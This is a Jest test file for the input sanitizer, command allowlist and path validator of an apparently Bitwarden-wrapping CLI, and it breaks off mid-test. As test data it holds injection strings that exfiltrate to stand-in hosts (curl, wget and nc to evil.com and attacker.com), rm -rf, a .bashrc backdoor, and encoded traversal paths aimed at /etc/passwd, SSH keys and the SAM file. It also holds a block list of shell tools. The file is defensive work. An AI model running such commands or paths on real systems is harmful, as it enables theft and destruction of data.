import { describe, it, expect, jest } from '@jest/globals';
import childProcess from 'child_process';
import fs from 'fs';
import os from 'os';
import path from 'path';
import { handleGet } from '../src/handlers/cli.js';
import { getSchema } from '../src/schemas/cli.js';
import {
  sanitizeInput,
  validateParameter,
  buildSafeCommand,
  isValidBitwardenCommand,
  validateFilePath,
} from '../src/utils/security.js';

describe('Security - Command Injection Protection', () => {
  describe('sanitizeInput', () => {
    it('should remove dangerous command separators', () => {
      const input = '; rm -rf /';
      const result = sanitizeInput(input);
      expect(result).toBe('rm -rf /');
      expect(result).not.toContain(';');
    });

    it('should remove logical operators', () => {
      const input = '&& cat /etc/passwd';
      const result = sanitizeInput(input);
      expect(result).toBe('cat /etc/passwd');
      expect(result).not.toContain('&&');
    });

    it('should remove pipe operators', () => {
      const input = '| nc attacker.com 4444';
      const result = sanitizeInput(input);
      expect(result).toBe('nc attacker.com 4444');
      expect(result).not.toContain('|');
    });

    it('should remove command substitution with backticks', () => {
      const input = '`whoami`';
      const result = sanitizeInput(input);
      expect(result).toBe('whoami');
      expect(result).not.toContain('`');
    });

    it('should remove command substitution with $() syntax', () => {
      const input = '$(id)';
      const result = sanitizeInput(input);
      expect(result).toBe('id');
      expect(result).not.toContain('$');
      expect(result).not.toContain('(');
      expect(result).not.toContain(')');
    });

    it('should remove newline injection attempts', () => {
      const input = '\n rm -rf /';
      const result = sanitizeInput(input);
      expect(result).toBe('rm -rf /');
      expect(result).not.toContain('\n');
    });

    it('should remove redirection operators', () => {
      const input = '> /tmp/evil.txt';
      const result = sanitizeInput(input);
      expect(result).toBe('/tmp/evil.txt');
      expect(result).not.toContain('>');
    });

    it('should handle XSS-style injection attempts', () => {
      const input = '<script>alert("xss")</script>';
      const result = sanitizeInput(input);
      expect(result).toBe('scriptalertxss/script');
      expect(result).not.toContain('<');
      expect(result).not.toContain('>');
    });

    it('should handle SQL injection patterns', () => {
      const input = "'; DROP TABLE users; --";
      const result = sanitizeInput(input);
      expect(result).toBe('DROP TABLE users --');
      expect(result).not.toContain("'");
      expect(result).not.toContain(';');
    });

    it('should preserve normal text', () => {
      const input = 'get item myitem';
      const result = sanitizeInput(input);
      expect(result).toBe('get item myitem');
    });

    it('should throw error for non-string input', () => {
      expect(() => sanitizeInput(123 as unknown as string)).toThrow(
        'Input must be a string',
      );
      expect(() => sanitizeInput(null as unknown as string)).toThrow(
        'Input must be a string',
      );
      expect(() => sanitizeInput(undefined as unknown as string)).toThrow(
        'Input must be a string',
      );
    });

    it('should collapse multiple spaces', () => {
      const input = 'get    item     test';
      const result = sanitizeInput(input);
      expect(result).toBe('get item test');
    });

    it('should trim whitespace', () => {
      const input = '  get item test  ';
      const result = sanitizeInput(input);
      expect(result).toBe('get item test');
    });
  });

  describe('validateParameter', () => {
    it('should accept normal values', () => {
      const result = validateParameter('normal-value');
      expect(result).toBe(true);
    });

    it('should accept values with spaces', () => {
      const result = validateParameter('value with spaces');
      expect(result).toBe(true);
    });

    it('should accept special characters that will be handled by spawn', () => {
      const result = validateParameter("value'with'quotes");
      expect(result).toBe(true);
    });

    it('should accept most dangerous characters (spawn handles them safely)', () => {
      const result = validateParameter('value;with;semicolons');
      expect(result).toBe(true);
    });

    it('should reject values with null bytes', () => {
      const result = validateParameter('value\0dangerous');
      expect(result).toBe(false);
    });

    it('should reject values with newlines', () => {
      expect(validateParameter('value\nwith\nnewlines')).toBe(false);
      expect(validateParameter('value\rwith\rcarriage')).toBe(false);
    });

    it('should return false for non-string input', () => {
      expect(validateParameter(123 as unknown as string)).toBe(false);
      expect(validateParameter(null as unknown as string)).toBe(false);
      expect(validateParameter(undefined as unknown as string)).toBe(false);
    });
  });

  describe('buildSafeCommand', () => {
    it('should build simple command with no parameters', () => {
      const result = buildSafeCommand('get');
      expect(result).toEqual(['get']);
    });

    it('should build command with safe parameters', () => {
      const result = buildSafeCommand('get', ['item', 'test-id']);
      expect(result).toEqual(['get', 'item', 'test-id']);
    });

    it('should sanitize base command', () => {
      const result = buildSafeCommand('get; rm -rf /', ['item']);
      expect(result).toEqual(['get rm -rf /', 'item']);
    });

    it('should keep parameters unchanged (spawn handles them safely)', () => {
      const result = buildSafeCommand('get', ['item', 'test; rm -rf /']);
      expect(result).toEqual(['get', 'item', 'test; rm -rf /']);
    });

    it('should handle empty parameters array', () => {
      const result = buildSafeCommand('status', []);
      expect(result).toEqual(['status']);
    });

    it('should handle parameters with quotes (spawn handles them safely)', () => {
      const result = buildSafeCommand('create', ['item', "test'with'quotes"]);
      expect(result).toEqual(['create', 'item', "test'with'quotes"]);
    });

    it('should reject parameters with null bytes', () => {
      expect(() => buildSafeCommand('get', ['item\0malicious'])).toThrow(
        'Invalid parameter detected',
      );
    });

    it('should reject parameters with newlines', () => {
      expect(() => buildSafeCommand('get', ['item\nmalicious'])).toThrow(
        'Invalid parameter detected',
      );
    });
  });

  describe('isValidBitwardenCommand', () => {
    it('should allow all commands used by our CLI handlers', () => {
      // Commands actually used in src/handlers/cli.ts
      const implementedCommands = [
        'lock',
        'unlock',
        'sync',
        'status',
        'list',
        'get',
        'generate',
        'create',
        'edit',
        'delete',
        'confirm',
        'move',
        'device-approval',
        'restore',
        'send',
      ];

      implementedCommands.forEach((cmd) => {
        expect(isValidBitwardenCommand(cmd)).toBe(true);
      });
    });

    it('should allow valid Bitwarden commands not yet implemented', () => {
      // Commands in whitelist but not yet implemented in handlers
      const additionalValidCommands = [
        'import',
        'export',
        'serve',
        'config',
        'login',
        'logout',
      ];

      additionalValidCommands.forEach((cmd) => {
        expect(isValidBitwardenCommand(cmd)).toBe(true);
      });
    });

    it('should allow valid commands with parameters', () => {
      expect(isValidBitwardenCommand('get item test-id')).toBe(true);
      expect(isValidBitwardenCommand('list items')).toBe(true);
      expect(isValidBitwardenCommand('create folder test')).toBe(true);
    });

    it('should block dangerous system commands', () => {
      const dangerousCommands = [
        'rm -rf /',
        'cat /etc/passwd',
        'wget http://evil.com',
        'curl -X POST',
        'nc -l 4444',
        'bash',
        'sh',
        'python',
        'node',
        'chmod +x',
        'sudo',
      ];

      dangerousCommands.forEach((cmd) => {
        expect(isValidBitwardenCommand(cmd)).toBe(false);
      });
    });

    it('should handle commands with leading/trailing whitespace', () => {
      expect(isValidBitwardenCommand('  get  ')).toBe(true);
      expect(isValidBitwardenCommand(' rm -rf / ')).toBe(false);
    });

    it('should be case-sensitive', () => {
      expect(isValidBitwardenCommand('GET')).toBe(false);
      expect(isValidBitwardenCommand('List')).toBe(false);
      expect(isValidBitwardenCommand('SYNC')).toBe(false);
    });
  });

  describe('Integration Tests - Complete Command Injection Protection', () => {
    it('should prevent command injection through buildSafeCommand', () => {
      // Simulate a malicious ID parameter
      const maliciousId = "; rm -rf /; echo 'hacked'";
      const command = buildSafeCommand('get', ['item', maliciousId]);

      // The command should be returned as an array where spawn() handles it safely
      expect(command).toEqual(['get', 'item', "; rm -rf /; echo 'hacked'"]);

      // Verify base command is still valid
      expect(isValidBitwardenCommand(command[0])).toBe(true);
    });

    it('should prevent complex injection attempts', () => {
      const maliciousInputs = [
        '$(curl http://evil.com/steal-data)',
        '`wget -O- http://attacker.com/payload`',
        '; cat /etc/passwd | nc attacker.com 4444',
        '&& echo "backdoor" >> ~/.bashrc',
        '|| rm -rf /',
      ];

      maliciousInputs.forEach((maliciousInput) => {
        const command = buildSafeCommand('get', ['item', maliciousInput]);

        // Should be returned as array - spawn() will treat malicious input as literal string
        expect(command).toEqual(['get', 'item', maliciousInput]);

        // Base command should still be valid
        expect(isValidBitwardenCommand('get')).toBe(true);
      });
    });

    it('should handle legitimate use cases correctly', () => {
      const legitimateInputs = [
        'my-important-item-123',
        'folder with spaces',
        'item-with-dashes',
        'CamelCaseItem',
        'item_with_underscores',
      ];

      legitimateInputs.forEach((input) => {
        const command = buildSafeCommand('get', ['item', input]);
        expect(command).toEqual(['get', 'item', input]);
        expect(isValidBitwardenCommand('get')).toBe(true);
      });
    });
  });

  describe('validateFilePath - Path Traversal Protection', () => {
    // Store original environment variable
    const originalEnv = process.env['BW_ALLOWED_DIRECTORIES'];

    beforeEach(() => {
      // Set up a default whitelist for tests
      // Use current working directory so relative paths work. Every entry
      // must exist on the runner, because allowlist entries are canonicalized
      // before any candidate is checked.
      const isWindows = process.platform === 'win32';
      const platformDirs = isWindows
        ? `C:/Users,${os.tmpdir()}`
        : '/tmp,/home/user';
      process.env['BW_ALLOWED_DIRECTORIES'] =
        `${process.cwd()},${platformDirs}`;
    });

    afterEach(() => {
      // Restore original environment variable
      if (originalEnv) {
        process.env['BW_ALLOWED_DIRECTORIES'] = originalEnv;
      } else {
        delete process.env['BW_ALLOWED_DIRECTORIES'];
      }
    });

    it('should accept valid relative file paths', () => {
      const validPaths = [
        'document.pdf',
        'folder/document.pdf',
        'my-folder/subfolder/file.txt',
        './local-file.txt',
      ];

      validPaths.forEach((path) => {
        expect(validateFilePath(path)).toBe(true);
      });
    });

    it('should accept absolute paths on Unix/Linux and Windows', () => {
      // Test only paths that are in the whitelist for this platform
      const isWindows = process.platform === 'win32';

      const validAbsolutePaths = isWindows
        ? [
            // Windows absolute paths - use forward slashes or raw strings
            'C:/Users/Documents/file.pdf',
            path.join(os.tmpdir(), 'data.json'),
          ]
        : [
            // Unix/Linux absolute paths
            '/home/user/document.pdf',
            '/tmp/file.txt',
          ];

      validAbsolutePaths.forEach((path) => {
        expect(validateFilePath(path)).toBe(true);
      });
    });

    it('should reject path traversal with ../', () => {
      const maliciousPaths = [
        '../etc/passwd',
        'folder/../../etc/passwd',
        './../../sensitive-file',
        'files/../../../system/config',
      ];

      maliciousPaths.forEach((path) => {
        expect(validateFilePath(path)).toBe(false);
      });
    });

    it('should reject path traversal with ..\\', () => {
      const maliciousPaths = [
        '..\\windows\\system32',
        'folder\\..\\..\\system',
        '.\\..\\..\\sensitive-file',
      ];

      maliciousPaths.forEach((path) => {
        expect(validateFilePath(path)).toBe(false);
      });
    });

    it('should reject paths ending with ..', () => {
      const maliciousPaths = ['folder/..', 'files/subfolder/..', 'path/to/..'];

      maliciousPaths.forEach((path) => {
        expect(validateFilePath(path)).toBe(false);
      });
    });

    it('should reject exactly ".." as path', () => {
      expect(validateFilePath('..')).toBe(false);
    });

    it('should reject paths with null bytes', () => {
      const maliciousPaths = [
        'file.txt\0.pdf',
        'document\0',
        '\0malicious.exe',
      ];

      maliciousPaths.forEach((path) => {
        expect(validateFilePath(path)).toBe(false);
      });
    });

    it('should reject UNC paths (network shares)', () => {
      const uncPaths = [
        '\\\\server\\share\\file.txt',
        '\\\\192.168.1.1\\public\\document.pdf',
        '\\\\evil-server\\malware.exe',
      ];

      uncPaths.forEach((path) => {
        expect(validateFilePath(path)).toBe(false);
      });
    });

    it('should reject empty or non-string paths', () => {
      expect(validateFilePath('')).toBe(false);
      expect(validateFilePath(null as unknown as string)).toBe(false);
      expect(validateFilePath(undefined as unknown as string)).toBe(false);
      expect(validateFilePath(123 as unknown as string)).toBe(false);
    });

    it('should accept paths with dots that are not traversal patterns', () => {
      const validPaths = [
        'file.with.dots.txt',
        'my.document.pdf',
        '.hidden-file',
        'folder/.config',
      ];

      validPaths.forEach((path) => {
        expect(validateFilePath(path)).toBe(true);
      });
    });

    describe('URL Encoding Bypasses', () => {
      it('should reject standard URL encoding of ../', () => {
        const encodedPaths = [
          '%2e%2e%2f%2e%2e%2f%2e%2e%2f', // ../../../
          '%2e%2e%2fetc%2fpasswd', // ../etc/passwd
          'folder%2f%2e%2e%2f%2e%2e%2f', // folder/../../
          '%2e%2e%5c%2e%2e%5c', // ..\..\
        ];

        encodedPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject double URL encoding', () => {
        const doubleEncodedPaths = [
          '%252e%252e%252f', // %2e%2e%2f → ../
          '%252e%252e%252f%252e%252e%252f', // ../../
          '%252e%252e%255c', // %2e%2e%5c → ..\
        ];

        doubleEncodedPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject triple URL encoding', () => {
        const tripleEncodedPaths = [
          '%25252e%25252e%25252f', // %252e%252e%252f → %2e%2e%2f → ../
        ];

        tripleEncodedPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });
    });

    describe('Unicode Character Bypasses', () => {
      it('should reject fullwidth Unicode dots (U+FF0E)', () => {
        const fullwidthPaths = [
          '\uFF0E\uFF0E/\uFF0E\uFF0E/', // ．．/．．/
          '\uFF0E\uFF0E/etc/passwd',
          'folder/\uFF0E\uFF0E/',
        ];

        fullwidthPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject Unicode division slash (U+2215)', () => {
        const divisionSlashPaths = [
          '..\u2215..\u2215', // ..∕..∕
          '..\u2215etc\u2215passwd',
        ];

        divisionSlashPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject other Unicode slash variants', () => {
        const unicodeSlashPaths = [
          '..\u2044..\u2044', // FRACTION SLASH (⁄)
          '..\u29F8..\u29F8', // BIG SOLIDUS (⧸)
          '..\uFF0F..\uFF0F', // FULLWIDTH SOLIDUS (／)
          '..\uFF3C..\uFF3C', // FULLWIDTH REVERSE SOLIDUS (＼)
          '..\u2216..\u2216', // SET MINUS (∖)
        ];

        unicodeSlashPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject mixed Unicode and ASCII traversal', () => {
        const mixedPaths = [
          '\uFF0E\uFF0E/etc/passwd', // ．．/etc/passwd
          '..\uFF0F..\uFF0F', // ../../../ with fullwidth slashes
        ];

        mixedPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });
    });

    describe('Whitespace Injection Bypasses', () => {
      it('should reject space-separated dots', () => {
        const spacePaths = [
          '. ./. ./', // . ./. ./
          '. . / . . /', // . . / . . /
        ];

        spacePaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });
    });

    describe('Protocol-Based Bypasses', () => {
      it('should reject file protocol URLs', () => {
        const fileProtocolPaths = [
          'file:///etc/passwd',
          'file:///c:/windows/system32/config/sam',
          'file://localhost/etc/shadow',
        ];

        fileProtocolPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject HTTP/HTTPS protocol URLs', () => {
        const httpPaths = [
          'http://evil.com/malware.exe',
          'https://attacker.com/payload.bin',
        ];

        httpPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject UNC paths with single backslash', () => {
        const singleBackslashPaths = [
          '\\localhost\\c$\\windows\\system32',
          '\\server\\share\\file.txt',
        ];

        singleBackslashPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });
    });

    describe('Complex Real-World Attack Scenarios', () => {
      it('should reject encoded /etc/passwd access attempts', () => {
        const etcPasswdAttacks = [
          '%2e%2e%2f%2e%2e%2f%2e%2e%2f%65%74%63%2f%70%61%73%73%77%64',
          '%2e%2e%2fetc%2fpasswd',
          '\uFF0E\uFF0E/etc/passwd',
        ];

        etcPasswdAttacks.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject Windows SAM file access attempts', () => {
        const samFileAttacks = [
          '\\localhost\\c$\\windows\\system32\\config\\sam',
          '%2e%2e%5c%2e%2e%5cwindows%5csystem32%5cconfig%5csam',
        ];

        samFileAttacks.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject SSH key access attempts', () => {
        const sshKeyAttacks = [
          '../../../home/user/.ssh/id_rsa',
          '%2e%2e%2f%2e%2e%2f%2e%2e%2fhome%2fuser%2f.ssh%2fid_rsa',
        ];

        sshKeyAttacks.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject environment and config file access', () => {
        const configAttacks = [
          '../../../.env',
          '%2e%2e%2f.env',
          '../../config/database.yml',
        ];

        configAttacks.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });
    });

    describe('Allowlist Directory Enforcement', () => {
      const originalEnv = process.env['BW_ALLOWED_DIRECTORIES'];

      afterEach(() => {
        // Restore original environment variable
        if (originalEnv) {
          process.env['BW_ALLOWED_DIRECTORIES'] = originalEnv;
        } else {
          delete process.env['BW_ALLOWED_DIRECTORIES'];
        }
      });

      it('should only allow files within whitelisted directories', () => {
        // Set up whitelist
        process.env['BW_ALLOWED_DIRECTORIES'] =
          '/tmp/bitwarden,/home/user/downloads';

        // These should be rejected (outside whitelist)
        const outsideWhitelist = [
          '/etc/passwd',
          '/home/user/documents/file.txt',
          '/var/log/system.log',
          'C:\\Windows\\System32\\config\\sam',
        ];

        outsideWhitelist.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should prevent traversal outside whitelisted directories', () => {
        process.env['BW_ALLOWED_DIRECTORIES'] = '/tmp/bitwarden';

        // Try to escape the whitelist with traversal
        const traversalAttempts = [
          '/tmp/bitwarden/../../../etc/passwd',
          '/tmp/bitwarden/../sensitive-file.txt',
        ];

        traversalAttempts.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      // The raw string is what reaches the filesystem, so a path whose decoded
      // form sits inside the allowlist must still be rejected if the raw form
      // differs from it.
      it('should reject paths whose decoded form differs from the raw form', () => {
        process.env['BW_ALLOWED_DIRECTORIES'] = '/tmp/bitwarden';

        const mismatchedPaths = [
          '/tmp/bitwarden%2Ffile.txt', // decodes to /tmp/bitwarden/file.txt
          '/tmp/bitwarden%2Fsub/', // decodes to /tmp/bitwarden/sub/
          '/tmp/bitwarden%252Ffile.txt', // double-encoded separator
          '/tmp%2Fbitwarden%2Ffile.txt', // encoded separators in ancestors
          '/tmp/bitwarden/a%20b.txt', // any decodable sequence
          '/tmp/bitwarden/café.txt', // NFD; NFC form differs
        ];

        mismatchedPaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should still accept plain paths within whitelisted directories', () => {
        process.env['BW_ALLOWED_DIRECTORIES'] = '/tmp/bitwarden';

        expect(validateFilePath('/tmp/bitwarden/file.txt')).toBe(true);
        expect(validateFilePath('/tmp/bitwarden/sub/')).toBe(true);
        expect(validateFilePath('/tmp/bitwarden/café.txt')).toBe(true);
      });

      it('should handle relative paths that resolve within whitelist', () => {
        process.env['BW_ALLOWED_DIRECTORIES'] = '/tmp/bitwarden';

        // Relative path that would resolve to /tmp/bitwarden
        // This depends on current working directory, so we test the behavior
        const relativePath = 'file.txt';
        const result = validateFilePath(relativePath);

        // Result depends on whether CWD is in whitelist
        // We just verify the function doesn't crash
        expect(typeof result).toBe('boolean');
      });

      it('should reject all paths when BW_ALLOWED_DIRECTORIES is unset', () => {
        delete process.env['BW_ALLOWED_DIRECTORIES'];

        const candidatePaths = [
          '/tmp/bitwarden-files/file.txt',
          '/tmp/file.txt',
          'document.pdf',
          'C:/Users/me/file.txt',
        ];

        candidatePaths.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should reject all paths when BW_ALLOWED_DIRECTORIES is empty or whitespace', () => {
        const emptyValues = ['', '   ', ',', ' , , '];

        emptyValues.forEach((value) => {
          process.env['BW_ALLOWED_DIRECTORIES'] = value;
          expect(validateFilePath('/tmp/bitwarden-files/file.txt')).toBe(false);
          expect(validateFilePath('document.pdf')).toBe(false);
        });
      });
    });

    describe('Edge Cases and Error Handling', () => {
      it('should handle very long paths gracefully', () => {
        const longPath = 'a/'.repeat(1000) + 'file.txt';
        const result = validateFilePath(longPath);
        expect(typeof result).toBe('boolean');
      });

      it('should stop decoding after max iterations to prevent DoS', () => {
        // Path that would require many decode iterations (> 5)
        let encoded = '../etc/passwd';
        for (let i = 0; i < 10; i++) {
          encoded = encodeURIComponent(encoded);
        }

        // Function should stop after 5 iterations and handle remaining encoded string
        // Since it will still have % characters after 5 decodes, it won't match any
        // dangerous patterns and will be checked against whitelist
        const result = validateFilePath(encoded);

        // Result depends on whether the heavily encoded string resolves to a whitelisted path
        // We just verify it doesn't crash
        expect(typeof result).toBe('boolean');
      });

      it('should handle mixed encoding and Unicode attacks', () => {
        const mixedAttacks = [
          '%2e%2e\uFF0F%2e%2e\uFF0F', // Mix of URL encoding and Unicode
          '\uFF0E\uFF0E%2F%2e%2e/', // Mix of fullwidth and encoded
        ];

        mixedAttacks.forEach((path) => {
          expect(validateFilePath(path)).toBe(false);
        });
      });

      it('should handle invalid URL encoding gracefully', () => {
        const invalidEncoded = [
          '%ZZ%YY%XX', // Invalid hex codes
          '%2', // Incomplete encoding
          '%', // Just a percent sign
        ];

        invalidEncoded.forEach((path) => {
          // Should either reject or handle gracefully
          const result = validateFilePath(path);
          expect(typeof result).toBe('boolean');
        });
      });
    });

    describe('Symlink Resolution (VULN-585)', () => {
      // Regression coverage for the lexical-prefix bypass: a symlink inside
      // an allowed directory whose target lives outside the allowlist must
      // be rejected once the candidate path is canonicalized.
      const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'bw-symlink-'));
      const allowedDir = fs.realpathSync.native(
        fs.mkdtempSync(path.join(tmpRoot, 'allowed-')),
      );
      const outsideDir = fs.realpathSync.native(
        fs.mkdtempSync(path.join(tmpRoot, 'outside-')),
      );
      const outsideFile = path.join(outsideDir, 'secret.txt');
      const insideFile = path.join(allowedDir, 'inside.txt');
      const symlinkToOutsideFile = path.join(allowedDir, 'link-to-secret.txt');
      const symlinkToOutsideDir = path.join(allowedDir, 'link-to-outside');

      const originalEnv = process.env['BW_ALLOWED_DIRECTORIES'];

      beforeAll(() => {
        fs.writeFileSync(outsideFile, 'outside-allowlist-secret\n');
        fs.writeFileSync(insideFile, 'inside-allowlist\n');
        fs.symlinkSync(outsideFile, symlinkToOutsideFile);
        fs.symlinkSync(outsideDir, symlinkToOutsideDir);
      });

      afterAll(() => {
        fs.rmSync(tmpRoot, { recursive: true, force: true });
        if (originalEnv) {
          process.env['BW_ALLOWED_DIRECTORIES'] = originalEnv;
        } else {
          delete process.env['BW_ALLOWED_DIRECTORIES'];
        }
      });

      beforeEach(() => {
        process.env['BW_ALLOWED_DIRECTORIES'] = allowedDir;
      });

      it('should reject a symlink inside the allowlist that targets a file outside', () => {
        expect(validateFilePath(symlinkToOutsideFile)).toBe(false);
      });

      it('should reject a path that traverses through a symlinked directory to a file outside', () => {
        const traversed = path.join(symlinkToOutsideDir, 'secret.txt');
        expect(validateFilePath(traversed)).toBe(false);
      });

      it('should still accept a real file inside the allowlist', () => {
        expect(validateFilePath(insideFile)).toBe(true);
      });

      it('should accept a not-yet-created file inside the allowlist', () => {
        const newFile = path.join(allowedDir, 'does-not-exist-yet.txt');
        expect(validateFilePath(newFile)).toBe(true);
      });

      it('should accept paths under an allowlist entry that is itself a symlink', () => {
        // Configure the allowlist via a symlink pointing at the real allowed
        // directory. After canonicalization both sides must resolve to the
        // same real path so legitimate files are still accepted.
        const symlinkedAllowEntry = path.join(tmpRoot, 'allow-link');
        fs.symlinkSync(allowedDir, symlinkedAllowEntry);
        try {
          process.env['BW_ALLOWED_DIRECTORIES'] = symlinkedAllowEntry;
          expect(validateFilePath(insideFile)).toBe(true);
          expect(validateFilePath(symlinkToOutsideFile)).toBe(false);
          // Candidates spelled through the symlinked entry, as with macOS
          // /tmp -> /private/tmp: an existing file and a download target
          // that does not exist yet.
          expect(
            validateFilePath(path.join(symlinkedAllowEntry, 'inside.txt')),
          ).toBe(true);
          expect(
            validateFilePath(
              path.join(symlinkedAllowEntry, 'not-yet-created.txt'),
            ),
          ).toBe(true);
          expect(
            validateFilePath(
              path.join(symlinkedAllowEntry, 'link-to-secret.txt'),
            ),
          ).toBe(false);
        } finally {
          fs.unlinkSync(symlinkedAllowEntry);
        }
      });

      describe('Dangling symlinks (VULN-1368)', () => {
        // A dangling symlink is judged by its target: writing through it
        // creates the file at the target, not at the link.
        const outsideAbsentFile = path.join(outsideDir, 'absent.txt');
        const outsideAbsentDir = path.join(outsideDir, 'absent-dir');
        const danglingToOutsideFile = path.join(allowedDir, 'dangling-file');
        const danglingToOutsideDir = path.join(allowedDir, 'dangling-dir');
        const danglingToInside = path.join(allowedDir, 'dangling-inside');
        const loopA = path.join(allowedDir, 'loop-a');
        const loopB = path.join(allowedDir, 'loop-b');
        // `..` in a link target is resolved physically by the kernel, so
        // `sub/../absent.txt` with `sub` -> outsideDir/deep names
        // outsideDir/absent.txt, not allowedDir/absent.txt.
        const deepOutsideDir = path.join(outsideDir, 'deep');
        const linkToDeepOutside = path.join(allowedDir, 'sub');
        const dotDotToOutsideFile = path.join(allowedDir, 'dotdot-file');
        const dotDotToOutsideDir = path.join(allowedDir, 'dotdot-dir');
        const dotDotToInside = path.join(allowedDir, 'dotdot-inside');

        beforeAll(() => {
          fs.symlinkSync(outsideAbsentFile, danglingToOutsideFile);
          fs.symlinkSync(outsideAbsentDir, danglingToOutsideDir);
          fs.mkdirSync(deepOutsideDir);
          fs.symlinkSync(deepOutsideDir, linkToDeepOutside);
          // Joined by hand: path.join would normalize `sub/..` away.
          fs.symlinkSync(
            ['sub', '..', 'absent.txt'].join(path.sep),
            dotDotToOutsideFile,
          );
          fs.symlinkSync(
            ['sub', '..', 'absent-dir'].join(path.sep),
            dotDotToOutsideDir,
          );
          fs.symlinkSync(
            ['..', path.basename(allowedDir), 'absent-inside.txt'].join(
              path.sep,
            ),
            dotDotToInside,
          );
          fs.symlinkSync(
            path.join(allowedDir, 'absent-inside.txt'),
            danglingToInside,
          );
          fs.symlinkSync(loopB, loopA);
          fs.symlinkSync(loopA, loopB);
        });

        it('should reject a dangling symlink whose absent target is outside the allowlist', () => {
          expect(fs.existsSync(outsideDir)).toBe(true);
          expect(fs.existsSync(outsideAbsentFile)).toBe(false);
          expect(validateFilePath(danglingToOutsideFile)).toBe(false);
        });

        it('should reject a path whose ancestor is a dangling symlink pointing outside the allowlist', () => {
          expect(
            validateFilePath(path.join(danglingToOutsideDir, 'file.txt')),
          ).toBe(false);
          expect(
            validateFilePath(path.join(danglingToOutsideDir, 'sub', 'f.txt')),
          ).toBe(false);
        });

        it('should reject a dangling symlink whose relative target leaves the allowlist through `..` after a symlinked component', () => {
          expect(fs.existsSync(outsideAbsentFile)).toBe(false);
          expect(validateFilePath(dotDotToOutsideFile)).toBe(false);
        });

        it('should reject a path whose ancestor is a dangling symlink leaving the allowlist through `..` after a symlinked component', () => {
          expect(
            validateFilePath(path.join(dotDotToOutsideDir, 'file.txt')),
          ).toBe(false);
        });

        it('should reject a dangling symlink below the allowlist entry even when its target is inside', () => {
          // Any link below the entry is refused: it can be retargeted after
          // validation.
          expect(validateFilePath(danglingToInside)).toBe(false);
          expect(validateFilePath(dotDotToInside)).toBe(false);
        });

        it('should reject a symlink cycle', () => {
          expect(validateFilePath(loopA)).toBe(false);
          expect(validateFilePath(path.join(loopA, 'file.txt'))).toBe(false);
        });

        it.each([
          ['an absolute', danglingToOutsideFile],
          ['a `..`-through-symlink relative', dotDotToOutsideFile],
        ])(
          'should reject a get attachment output set to a dangling symlink with %s target without spawning bw',
          async (_label, output) => {
            const args = {
              object: 'attachment',
              id: 'file.txt',
              itemid: 'item-id',
              output: output + path.sep,
            };
            expect(getSchema.safeParse(args).success).toBe(false);

            const spawnSpy = jest
              .spyOn(childProcess, 'spawn')
              .mockImplementation(() => {
                throw new Error('bw must not be spawned');
              });
            try {
              const result = await handleGet(args);
              expect(result.isError).toBe(true);
              expect(spawnSpy).not.toHaveBeenCalled();
            } finally {
              spawnSpy.mockRestore();
            }
            expect(fs.existsSync(outsideAbsentFile)).toBe(false);
          },
        );
      });
    });

    describe('UNC and device paths (VULN-1371)', () => {
      // Windows treats forward slashes as separators, so each of these
      // resolves to a UNC or device path. Opening one sends the user's
      // NetNTLM response to the host, so validation must reject them before
      // any filesystem call, regardless of the platform the server runs on.
      const uncInputs = [
        '//host/share/x',
        '/\\host\\share\\x',
        '//?/UNC/host/share/x',
        '\\/host/share/x',
        '\\\\?\\C:\\x',
        '\\\\.\\pipe\\x',
        '//./pipe/x',
      ];
      const fsSpyMethods = [
        'realpathSync',
        'lstatSync',
        'statSync',
        'existsSync',
        'readlinkSync',
        'accessSync',
        'openSync',
        'readdirSync',
      ] as const;

      // Spies on fs.realpathSync.native and the synchronous fs calls a path
      // check could make. The realpathSync spy does not carry the original's
      // `native` property, so the native spy is re-attached to it.
      const spyOnFs = () => {
        const nativeSpy = jest.spyOn(fs.realpathSync, 'native');
        const methodSpies = fsSpyMethods.map((method) =>
          jest.spyOn(fs as unknown as Record<string, () => unknown>, method),
        );
        Object.assign(fs.realpathSync, { native: nativeSpy });
        return [...methodSpies.reverse(), nativeSpy];
      };
      const originalEnv = process.env['BW_ALLOWED_DIRECTORIES'];
      const allowedRoot = path.parse(process.cwd()).root;

      afterEach(() => {
        if (originalEnv) {
          process.env['BW_ALLOWED_DIRECTORIES'] = originalEnv;
        } else {
          delete process.env['BW_ALLOWED_DIRECTORIES'];
        }
      });

      it('should treat every input as a UNC or device path under Windows path semantics', () => {
        uncInputs.forEach((input) => {
          expect(path.win32.resolve(input)).toMatch(/^\\\\/);
        });
      });

      it('should reject UNC inputs even when the allowlist covers their POSIX resolution', () => {
        process.env['BW_ALLOWED_DIRECTORIES'] = allowedRoot;
        uncInputs.forEach((input) => {
          expect(validateFilePath(input)).toBe(false);
        });
      });

      it.each([
        ['unset', undefined],
        ['set', allowedRoot],
      ])(
        'should make no filesystem call on UNC inputs with BW_ALLOWED_DIRECTORIES %s',
        (_label, allowlist) => {
          if (allowlist === undefined) {
            delete process.env['BW_ALLOWED_DIRECTORIES'];
          } else {
            process.env['BW_ALLOWED_DIRECTORIES'] = allowlist;
          }

          const spies = spyOnFs();
          try {
            uncInputs.forEach((input) => {
